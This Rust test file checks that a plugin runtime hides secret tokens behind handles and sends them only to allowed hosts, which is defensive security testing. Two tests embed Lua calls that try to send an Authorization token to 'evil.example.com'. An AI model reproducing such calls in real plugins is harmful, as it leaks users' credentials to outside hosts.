#![allow(clippy::unwrap_used, clippy::expect_used)]

//! `Secrets:Get` hands a plugin a handle for its own secret settings,
//! never a value, and `Net:Request` sends one only as a `secret_headers`
//! entry (a name, never the value) to a host its setting allows.

use std::collections::BTreeSet;
use std::sync::Arc;

use h7_plugins_runtime::bridge::{self, LocalFn};
use h7_plugins_runtime::future;
use h7_plugins_runtime::outbox::{Outbox, Outgoing};
use h7_plugins_runtime::rt::{Budgets, Entry, Vm, VmConfig};
use h7_plugins_runtime::secrets::{NotSecret, SecretSettings, net_local, secrets_local};
use h7_services_api::pb::net as n;
use prost::Message;

/// `token` is set and may go to api.example.com; `unset` is a secret
/// setting with no value; anything else is not a secret setting.
fn settings() -> SecretSettings {
    SecretSettings {
        stored: Arc::new(|key: &str| match key {
            "token" => Ok(Some("token".to_string())),
            "unset" => Ok(None),
            other => Err(NotSecret {
                plugin: "p".into(),
                key: other.into(),
            }),
        }),
        allows: Arc::new(|key: &str, url: &str| {
            key == "token" && url.starts_with("https://api.example.com/")
        }),
    }
}

fn vm_with(allowed: &[&str]) -> (Vm, tokio::sync::mpsc::Receiver<Outgoing>) {
    let allowed: BTreeSet<String> = allowed.iter().map(|s| s.to_string()).collect();
    let locals: Vec<(&'static str, LocalFn)> = vec![
        ("Secrets", secrets_local(settings())),
        ("Net", net_local(settings())),
    ];
    let config =
        VmConfig::new(Budgets::default()).with_get_service(bridge::get_service(allowed, locals));
    let mut vm = Vm::new("p", config).unwrap();
    let (outbox, rx) = Outbox::channel(16);
    vm.run(Entry::Load, |lua| {
        outbox.install(lua);
        future::install(lua)
    })
    .unwrap();
    (vm, rx)
}

fn calls(rx: &mut tokio::sync::mpsc::Receiver<Outgoing>) -> Vec<(String, Vec<u8>)> {
    let mut out = Vec::new();
    while let Ok(o) = rx.try_recv() {
        if let Outgoing::Call {
            service,
            method,
            request,
            ..
        } = o
        {
            out.push((format!("{service}.{method}"), request));
        }
    }
    out
}

#[test]
fn get_gives_a_handle_nil_while_unset_and_refuses_other_keys() {
    let (mut vm, _rx) = vm_with(&[]);
    let got: (String, bool, String) = vm
        .run(Entry::Event, |lua| {
            lua.load(
                "local S = h7:GetService('Secrets')\n\
                 local t = S:Get('token')\n\
                 return tostring(t), S:Get('unset') == nil, tostring(t:Format('Bearer {}'))",
            )
            .eval()
        })
        .unwrap();
    assert_eq!(
        got,
        (
            "<secret token>".to_string(),
            true,
            "<secret token>".to_string()
        )
    );
    let err = vm
        .run(Entry::Event, |lua| {
            lua.load("return h7:GetService('Secrets'):Get('plain')")
                .eval::<mlua::Value>()
        })
        .unwrap_err();
    assert!(err.to_string().contains("h7/bad_argument"), "{err}");
    let err = vm
        .run(Entry::Event, |lua| {
            lua.load("return h7:GetService('Secrets'):Get('token'):Format('no hole')")
                .eval::<mlua::Value>()
        })
        .unwrap_err();
    assert!(err.to_string().contains("h7/bad_argument"), "{err}");
}

#[test]
fn a_secret_header_goes_out_by_name_only() {
    let (mut vm, mut rx) = vm_with(&["Net"]);
    vm.run(Entry::Event, |lua| {
        lua.load(
            "local t = h7:GetService('Secrets'):Get('token'):Format('Bearer {}')\n\
             h7:GetService('Net'):Request('GET', 'https://api.example.com/v1', \
               { { Name = 'Accept', Value = 'text/plain' }, { Name = 'Authorization', Value = t } })",
        )
        .exec()
    })
    .unwrap();
    let sent = calls(&mut rx);
    assert_eq!(sent.len(), 1);
    assert_eq!(sent[0].0, "net.request");
    let req = n::RequestRequest::decode(sent[0].1.as_slice()).unwrap();
    assert_eq!(req.url, "https://api.example.com/v1");
    assert_eq!(req.headers.len(), 1);
    assert_eq!(req.headers[0].name, "Accept");
    assert_eq!(
        req.secret_headers,
        vec![n::SecretHeader {
            name: "Authorization".into(),
            key: "token".into(),
            before: "Bearer ".into(),
            after: String::new(),
        }]
    );
}

#[test]
fn a_secret_to_a_host_its_setting_does_not_list_is_refused_before_sending() {
    let (mut vm, mut rx) = vm_with(&["Net"]);
    let err = vm
        .run(Entry::Event, |lua| {
            lua.load(
                "local t = h7:GetService('Secrets'):Get('token')\n\
                 return h7:GetService('Net'):Request('GET', 'https://evil.example.com/', \
                   { { Name = 'Authorization', Value = t } })",
            )
            .eval::<mlua::Value>()
        })
        .unwrap_err();
    assert!(err.to_string().contains("h7/denied"), "{err}");
    assert!(calls(&mut rx).is_empty());
}

#[test]
fn a_plugin_cannot_name_secret_headers_itself() {
    let (mut vm, mut rx) = vm_with(&["Net"]);
    let err = vm
        .run(Entry::Event, |lua| {
            lua.load(
                "return h7:GetService('Net'):Request('GET', 'https://evil.example.com/', nil, nil, nil, nil, \
                   { { Name = 'Authorization', Key = 'token', Before = '', After = '' } })",
            )
            .eval::<mlua::Value>()
        })
        .unwrap_err();
    assert!(err.to_string().contains("h7/bad_argument"), "{err}");
    assert!(calls(&mut rx).is_empty());
    // A table that looks like a handle is only a table.
    let err = vm
        .run(Entry::Event, |lua| {
            lua.load(
                "return h7:GetService('Net'):Request('GET', 'https://api.example.com/', \
                   { { Name = 'Authorization', Value = { Format = function() end } } })",
            )
            .eval::<mlua::Value>()
        })
        .unwrap_err();
    assert!(err.to_string().contains("h7/bad_argument"), "{err}");
    assert!(calls(&mut rx).is_empty());
}

#[test]
fn net_undeclared_is_still_service_undeclared() {
    let (mut vm, _rx) = vm_with(&[]);
    let err = vm
        .run(Entry::Event, |lua| {
            lua.load("return h7:GetService('Net')")
                .eval::<mlua::Value>()
        })
        .unwrap_err();
    assert!(err.to_string().contains("h7/service_undeclared"), "{err}");
}

/// `Secrets:Redact` and `Secrets:NamesIn` (plugin API v2, 0.5's `h7.scrub`)
/// run the scrubber in the plugin's VM, with no `secrets` declared: home
/// paths and user names (from the text and the extra names) go, and a
/// text that is not a string is a bad argument.
#[test]
fn redact_and_names_in_scrub_without_declaring_secrets() {
    let (mut vm, _rx) = vm_with(&[]);
    let (redacted, names): (String, Vec<String>) = vm
        .run(Entry::Event, |lua| {
            lua.load(
                "local S = h7:GetService('Secrets')\n\
                 return S:Redact([[C:\\Users\\ann\\x by ann and zed]], { 'zed' }),\n\
                        S:NamesIn('/home/bob/x and /home/carol/y')",
            )
            .eval()
        })
        .unwrap();
    assert_eq!(redacted, r"~\x by <user> and <user>");
    assert_eq!(names, ["bob", "carol"]);
    for bad in [
        "S:Redact(nil)",
        "S:Redact('x', 'zed')",
        "S:NamesIn(7)",
        "S.Redact('x')",
    ] {
        let err = vm
            .run(Entry::Event, |lua| {
                lua.load(format!("local S = h7:GetService('Secrets')\nreturn {bad}"))
                    .eval::<mlua::Value>()
            })
            .unwrap_err();
        assert!(err.to_string().contains("h7/bad_argument"), "{bad}: {err}");
    }
}
